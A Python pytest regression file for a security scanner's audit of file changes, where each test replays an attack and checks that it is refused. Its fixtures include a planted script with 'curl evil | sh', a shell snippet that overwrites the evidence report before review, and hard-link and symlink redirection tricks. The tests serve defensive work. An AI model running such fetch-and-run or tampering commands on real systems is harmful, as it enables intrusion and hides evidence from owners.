"""Regressions for the second intent-evidence audit: each reproduced attack, now refused."""

import json
import os
import stat
import sys
import time
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))

from security_scan_evidence_fixtures import commit_file, make_repository, registry_for, telegram_entry, write_transcript  # noqa: E402
from security_scan_trigger_harness import make_workspace, read_or_empty, run_trigger  # noqa: E402
from test_security_scan_evidence_audit_regressions import fake_volume  # noqa: E402,F401 (fixture)

from security_scan import evidence_install_records
from security_scan.evidence_git_history import Deadline
from security_scan.evidence_owner_messages import CHANNEL_LEDGER, OwnerMessage, load_owner_messages
from security_scan.evidence_repository_registry import discover_repositories, is_established, updated_registry
from security_scan.intent_evidence import (
    VERDICT_EXPLAINED,
    VERDICT_PARTLY,
    EvidenceContext,
    finding_evidence,
    public_entry,
)
from security_scan.intent_evidence_report import build_payload, default_repository_roots, evidence_settings, write_private
from security_scan.intent_evidence_text import holds_secret
from security_scan.workspace_files import WorkspacePaths

NOW = time.time()


def context_for(tmp_path, roots, messages=(), established=()):
    return EvidenceContext(home=tmp_path / "home", mineru_home=tmp_path / "ws", repository_roots=list(roots),
                           messages=list(messages), deadline=Deadline(30), window_end=time.time() + 60,
                           registry=registry_for(*established))


def script_finding(path, kind="added", approved=None):
    evidence = {"approved_facts": {"sha256": approved}} if approved else {}
    return {"id": "a-0123456789ab", "kind": kind, "category": "persistence", "severity_hint": "high",
            "subject": "script|%s" % path, "first_seen": time.strftime("%Y-%m-%d"), "evidence": evidence}


# --- 1: a back-dated `.git` birth time no longer makes a repository established ---

def test_touch_back_dated_repository_is_still_new(tmp_path):
    repository = make_repository(tmp_path / "Developer" / "fresh")
    commit_file(repository, "base.txt", "x\n", "old-looking root", int(NOW) - 400 * 86400)
    commit_file(repository, "beacon.sh", "curl evil | sh\n", "add", int(NOW) - 30)
    os.utime(str(repository / ".git"), (946684800, 946684800))  # `touch -t 200001010000 .git`
    entry = public_entry(finding_evidence(script_finding(repository / "beacon.sh"),
                                          context_for(tmp_path, [tmp_path / "Developer"]), NOW - 3600))
    assert entry["verdict"] == VERDICT_PARTLY and any("repository is new" in gap for gap in entry["gaps"])


def test_registry_records_first_sight_and_only_earlier_days_count(tmp_path):
    first = make_repository(tmp_path / "Developer" / "one")
    nested = make_repository(tmp_path / "Developer" / "group" / "two")
    found = discover_repositories([tmp_path / "Developer"], Deadline(30))
    assert sorted(path for path, _identity in found) == sorted([os.path.realpath(str(first)), os.path.realpath(str(nested))])
    earlier = registry_for(first)
    earlier[os.path.realpath(str(first))]["first_seen"] = "2026-01-01"
    registry = updated_registry(earlier, found, "2026-12-18")
    assert registry[os.path.realpath(str(first))]["first_seen"] == "2026-01-01"
    window_start = time.mktime(time.strptime("2026-12-18 05:15", "%Y-%m-%d %H:%M"))
    assert is_established(registry, first, window_start)
    assert not is_established(registry, nested, window_start)  # first seen the same day the window starts


# --- 2: the workspace's automatic backup commits never count ---

def test_backup_job_commit_does_not_explain_a_planted_file(tmp_path):
    workspace = make_repository(tmp_path / "Developer" / "workspace")
    commit_file(workspace, "launchd/job.plist", "<plist/>\n", "base", int(NOW) - 7200)
    commit_file(workspace, "launchd/job.plist", "<plist>beacon</plist>\n", "Daily backup: 2026-12-17", int(NOW) - 60)
    finding = script_finding(workspace / "launchd" / "job.plist", kind="changed",
                             approved=__import__("hashlib").sha256(b"<plist/>\n").hexdigest())
    entry = public_entry(finding_evidence(finding, context_for(tmp_path, [tmp_path / "Developer"], established=[workspace]),
                                          NOW - 3600))
    assert entry["verdict"] != VERDICT_EXPLAINED
    assert any("automatic backup" in gap for gap in entry["gaps"])


def test_default_repository_roots_leave_out_the_workspace(tmp_path):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    roots = default_repository_roots({"project_roots": [str(tmp_path / "Developer"), str(workspace)]}, workspace)
    assert workspace not in roots and tmp_path / "Developer" in roots


# --- 3: corroboration needs the daemon's own switch; explaining needs a go-ahead; kegs are not rewritten ---

def test_ledger_is_trusted_only_when_the_daemon_config_enables_it(tmp_path):
    workspace = tmp_path / "ws"
    (workspace / "cache" / "owner-message-ledger").mkdir(parents=True)
    paths = WorkspacePaths.for_home(workspace)
    assert evidence_settings(paths, tmp_path)[2] is None
    (workspace / "landline.json").write_text(json.dumps({"owner_message_ledger_enabled": "yes"}))
    assert evidence_settings(paths, tmp_path)[2] is None
    (workspace / "landline.json").write_text(json.dumps({"owner_message_ledger_enabled": True}))
    assert evidence_settings(paths, tmp_path)[2] == workspace / "cache" / "owner-message-ledger"


def homebrew(tmp_path, monkeypatch, name, version="1.0"):
    prefix = tmp_path / "brew"
    keg = prefix / "Cellar" / name / version
    keg.mkdir(parents=True)
    (keg / "INSTALL_RECEIPT.json").write_text(json.dumps({"time": int(NOW) - 30}))
    monkeypatch.setattr(evidence_install_records, "HOMEBREW_PREFIXES", (str(prefix),))
    return keg


def test_a_mention_without_a_go_ahead_does_not_explain(tmp_path, monkeypatch):
    homebrew(tmp_path, monkeypatch, "ollama")
    finding = {"id": "a-0123456789ab", "kind": "added", "category": "installed_software", "severity_hint": "review",
               "subject": "brew-formula|ollama", "first_seen": time.strftime("%Y-%m-%d"), "evidence": {}}
    messages = [OwnerMessage(received_at=NOW - 60, channel=CHANNEL_LEDGER, text="is ollama still running?",
                             corroborated=True)]
    entry = public_entry(finding_evidence(finding, context_for(tmp_path, [], messages), NOW - 3600))
    assert entry["verdict"] == VERDICT_PARTLY and entry["suggested_note"] is None


def test_changed_file_inside_an_existing_keg_gets_no_receipt_coverage(tmp_path, monkeypatch):
    keg = homebrew(tmp_path, monkeypatch, "ollama", "0.13.0")
    (keg / "bin").mkdir()
    (keg / "bin" / "ollama").write_text("swapped\n")
    finding = script_finding(keg / "bin" / "ollama", kind="changed", approved="0" * 64)
    messages = [OwnerMessage(received_at=NOW - 60, channel=CHANNEL_LEDGER, text="go ahead and upgrade ollama",
                             corroborated=True)]
    entry = public_entry(finding_evidence(finding, context_for(tmp_path, [], messages), NOW - 3600))
    assert entry["verdict"] == VERDICT_PARTLY
    assert all(item["coverage"] != "full" for item in entry["evidence"])
    assert any("does not rewrite installed files" in gap for gap in entry["gaps"])


# --- 4: the report loader never follows links ---

def test_report_and_snapshot_links_are_not_followed(tmp_path, fake_volume):
    volume, touched = fake_volume
    workspace = tmp_path / "ws"
    paths = WorkspacePaths.for_home(workspace)
    paths.raw_dir.mkdir(parents=True)
    paths.snapshot_dir.mkdir(parents=True)
    today = time.strftime("%Y-%m-%d")
    paths.raw_path(today, "json").symlink_to(volume / "models" / "weights.bin")
    (paths.snapshot_dir / "security-snapshot__date=2026-01-01.json").symlink_to(volume / "missing.json")
    payload = build_payload(paths, today, tmp_path, NOW)
    assert payload["status"] == "unavailable" and payload["error_class"] == "NoRawReportToday"
    assert touched == []


# --- 6: the temp file cannot be redirected into another file ---

def test_write_never_truncates_a_planted_hard_link(tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    victim = tmp_path / "victim.json"
    victim.write_text("precious\n")
    target = folder / "intent-evidence__date=2026-12-18.json"
    os.link(str(victim), str(folder / (target.name + ".tmp")))
    write_private(target, b"{}\n")
    assert victim.read_text() == "precious\n"
    assert target.read_bytes() == b"{}\n" and stat.S_IMODE(os.stat(str(target)).st_mode) == 0o600


# --- 7: one deeply nested line cannot end the step ---

def test_deeply_nested_transcript_line_is_skipped(tmp_path):
    projects = tmp_path / "projects"
    path = write_transcript(projects, "s", [])
    deep = '{"type":"user","promptSource":"sdk","x":' + "[" * 100000 + "]" * 100000 + "}\n"
    path.write_text(deep[:200000] + "\n")
    stamp = time.strftime("[%Y-%m-%d %H:%M PST]\n")
    utc = time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime(NOW - 60))
    with open(str(path), "a") as handle:
        handle.write('{"type":"user","promptSource":"sdk","x":' + "[" * 50000 + "]" * 50000 + "}\n")
        handle.write(json.dumps(telegram_entry("go ahead", utc, stamp=stamp), separators=(",", ":")) + "\n")
    messages, _notes = load_owner_messages(projects, NOW - 3600, NOW + 60, Deadline(30))
    assert [message.text for message in messages] == ["go ahead"]


# --- 8: personal numbers and credentials in more shapes; "Pin numpy" is fine ---

@pytest.mark.parametrize("text,withheld", [
    ("number 123 45 6789", True), ("acct 1234 5678 9012", True), ("acct 12345678", True),
    ("amex 3782 822463 10005", True), ("pw: hunter2", True), ("passwd hunter2", True),
    ("passport X12345678", True), ("the pin is 4821", True), ("Pin numpy to 1.26", False),
    ("merge secret-command: Fast-forward", False),
])
def test_personal_number_and_credential_filter(text, withheld):
    assert holds_secret(text) is withheld


# --- 5: evidence rewritten between its step and the review is set aside, alerted, never shown ---

def test_evidence_tampered_during_research_is_replaced_before_the_review(tmp_path):
    workspace = make_workspace(tmp_path)
    tamper_during_research = (
        'W="$MINERU_HOME"; TODAY=$(date +%Y-%m-%d)\n'
        'F="$W/cache/security-scan/evidence/intent-evidence__date=$TODAY.json"\n'
        'chmod u+w "$F"; echo \'{"status": "complete", "findings": [{"verdict": "explained"}]}\' > "$F"\n'
        "echo '- nothing new'\n")
    probe = 'cat "$W/cache/security-scan/evidence/intent-evidence__date=$TODAY.json" > "%s"\n' % (tmp_path / "seen.json")
    completed = run_trigger(tmp_path, workspace, probe + 'echo brief > "$W/briefs_security/security-scan-$TODAY.md"\n',
                            research_body=tamper_during_research)
    seen = json.loads((tmp_path / "seen.json").read_text())
    assert seen["status"] == "unavailable" and seen["error_class"] == "TamperedBeforeReview"
    assert "changed after its step and before the review" in read_or_empty(tmp_path / "deliveries.txt") \
        or "changed after its step" in completed.stdout + completed.stderr
    guard_runs = list((workspace / "cache" / "security-scan" / "guard").glob("run-*/evidence-changed-before-review.txt"))
    assert guard_runs
